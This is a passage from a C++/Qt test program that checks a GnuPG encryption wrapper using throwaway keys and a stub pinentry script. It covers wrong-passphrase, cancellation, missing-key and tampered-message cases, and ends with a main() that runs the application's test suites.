                "  ans=$(cat '" + answer.toUtf8() + "' 2>/dev/null)\n"
                "  case \"$line\" in\n"
                "    GETPIN*) case \"$ans\" in\n"
                "        CANCEL) echo 'ERR 83886179 Operation cancelled <Pinentry>' ;;\n"
                "        SLEEP) sleep 20; echo 'ERR 83886179 Operation cancelled <Pinentry>' ;;\n"
                "        *) echo \"D $ans\"; echo OK ;;\n"
                "      esac ;;\n"
                "    BYE*) echo OK; exit 0 ;;\n"
                "    *) echo OK ;;\n"
                "  esac\n"
                "done\n");
        f.close();
        f.setPermissions(QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        QFile c(home.path() + "/gpg-agent.conf");
        c.open(QIODevice::WriteOnly);
        c.write("pinentry-program " + home.path().toUtf8() + "/pinentry.sh\ndefault-cache-ttl 0\nmax-cache-ttl 0\n");
        c.close();
    }
    auto setAnswer = [&](const QByteArray &a) { QFile f(answer); f.open(QIODevice::WriteOnly); f.write(a); };
    int code = -1;
    gpgRun({"--passphrase", "", "--quick-gen-key", "Plain Key <plain@example.org>", "future-default", "default", "never"}, {}, &code);
    CHECK(code == 0, "pgp: test key without passphrase");
    gpgRun({"--pinentry-mode", "loopback", "--passphrase", "pgp-pass-1",
            "--quick-gen-key", "Pass Key <pass@example.org>", "future-default", "default", "never"}, {}, &code);
    CHECK(code == 0, "pgp: test key with passphrase");
    // a public key whose secret is elsewhere
    {
        QTemporaryDir other;
        QFile::setPermissions(other.path(), QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        qputenv("GNUPGHOME", other.path().toUtf8());
        gpgRun({"--passphrase", "", "--quick-gen-key", "Elsewhere <else@example.org>", "future-default", "default", "never"});
        const QByteArray pub = gpgRun({"--armor", "--export", "else@example.org"});
        QProcess::execute(QStringLiteral("gpgconf"), {"--kill", "all"});
        qputenv("GNUPGHOME", home.path().toUtf8());
        gpgRun({"--import"}, pub);
    }
    QString err;
    const QList<pgp::KeyInfo> keys = pgp::listKeys(&err);
    QString plainFpr, passFpr, elseFpr;
    bool elseSecret = true;
    for (const pgp::KeyInfo &k : keys) {
        if (k.userId.startsWith("Plain Key")) plainFpr = k.fingerprint;
        if (k.userId.startsWith("Pass Key")) passFpr = k.fingerprint;
        if (k.userId.startsWith("Elsewhere")) { elseFpr = k.fingerprint; elseSecret = k.hasSecret; }
    }
    CHECK(keys.size() == 3 && plainFpr.size() >= 40 && passFpr.size() >= 40 && !elseFpr.isEmpty(),
          qPrintable(QStringLiteral("pgp: three keys listed (%1) %2").arg(keys.size()).arg(err)));
    CHECK(!elseSecret, "pgp: a key with only its public part is marked so");

    const QByteArray secret = "-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA test ключ\n-----END OPENSSH PRIVATE KEY-----\n";
    QByteArray armored, back;
    CHECK(pgp::encrypt(secret, plainFpr, &armored, &err) && pgp::isMessage(armored) && !armored.contains("AAAA"),
          qPrintable("pgp: encrypt " + err));
    CHECK(pgp::decrypt(armored, &back, &err) && back == secret, qPrintable("pgp: decrypt gives the same bytes " + err));

    QByteArray armored2;
    CHECK(pgp::encrypt(secret, passFpr, &armored2, &err), "pgp: encrypt to the key with a passphrase");
    setAnswer("wrong-one");
    back.clear();
    CHECK(!pgp::decrypt(armored2, &back, &err) && err.contains("Wrong") && back.isEmpty(),
          qPrintable("pgp: wrong PGP passphrase is reported: " + err));
    setAnswer("CANCEL");
    CHECK(!pgp::decrypt(armored2, &back, &err) && err.contains("cancelled"), qPrintable("pgp: cancelled window is reported: " + err));
    setAnswer("SLEEP");
    {
        QElapsedTimer t; t.start();
        std::atomic<bool> stop{false};
        std::thread th([&] { std::this_thread::sleep_for(std::chrono::milliseconds(700)); stop = true; });
        const bool ok = pgp::decrypt(armored2, &back, &err, [&] { return stop.load(); });
        th.join();
        CHECK(!ok && err == "Cancelled." && t.elapsed() < 8000,
              qPrintable(QStringLiteral("pgp: closing the tab stops the wait (%1 ms) %2").arg(t.elapsed()).arg(err)));
    }
    QProcess::execute(QStringLiteral("gpgconf"), {"--kill", "gpg-agent"});   // the sleeping pinentry goes too
    setAnswer("pgp-pass-1");
    err.clear();
    CHECK(pgp::decrypt(armored2, &back, &err) && back == secret, qPrintable("pgp: right PGP passphrase opens it " + err));

    QByteArray armored3;
    CHECK(pgp::encrypt(secret, elseFpr, &armored3, &err), "pgp: can encrypt to a public-only key");
    CHECK(!pgp::decrypt(armored3, &back, &err) && err.contains("not on this computer"),
          qPrintable("pgp: no secret key is reported: " + err));

    // a damaged message is refused by the integrity check (not just the armor's CRC):
    // flip bits in the encrypted body and drop the CRC line
    {
        QList<QByteArray> lines = armored.split('\n');
        QByteArray body;
        int first = -1, last = -1;
        for (int i = 0; i < lines.size(); ++i) {
            if (lines[i].startsWith("-----BEGIN")) continue;
            if (lines[i].startsWith("-----END") || lines[i].startsWith("=")) { if (last < 0) last = i; continue; }
            if (first < 0 && !lines[i].isEmpty() && !lines[i].contains(':')) first = i;
            if (first >= 0 && last < 0) body += lines[i];
        }
        QByteArray bin = QByteArray::fromBase64(body);
        bin[bin.size() - 10] = char(bin[bin.size() - 10] ^ 0x55);
        const QByteArray bad = "-----BEGIN PGP MESSAGE-----\n\n" + bin.toBase64() + "\n-----END PGP MESSAGE-----\n";
        back.clear();
        CHECK(!pgp::decrypt(bad, &back, &err) && back.isEmpty(), qPrintable("pgp: a changed message is refused: " + err));
    }

    const QString saved = pgp::gpgProgram();
    pgp::setGpgProgram("/nonexistent/gpg");
    CHECK(!pgp::encrypt(secret, plainFpr, &armored, &err) && err.contains("not found"), "pgp: missing gpg is explained");
    pgp::setGpgProgram(saved);

    QProcess::execute(QStringLiteral("gpgconf"), {"--kill", "all"});
    if (oldHome.isEmpty()) qunsetenv("GNUPGHOME"); else qputenv("GNUPGHOME", oldHome);
#endif
}

int main(int argc, char **argv)
{
    QCoreApplication app(argc, argv);
    if (sodium_init() < 0) {
        std::printf("libsodium could not start\n");
        return 2;
    }
    QTemporaryDir tmp;
    testVault(tmp.path());
    testProtected();
    testSafeText();
    testKeyPassphrase();
    testJournal(tmp.path());
    testFileNames();
    testPaste();
    testHistory();
    testKnownHosts(tmp.path());
    testMinisign();
    testUpdates();
    testShadowsocks();
    testPgp();
    testBackgroundThreads();
    std::printf("\n%s (%d failures)\n", g_fail ? "FAILED" : "ALL PASSED", g_fail);
    return g_fail ? 1 : 0;
}
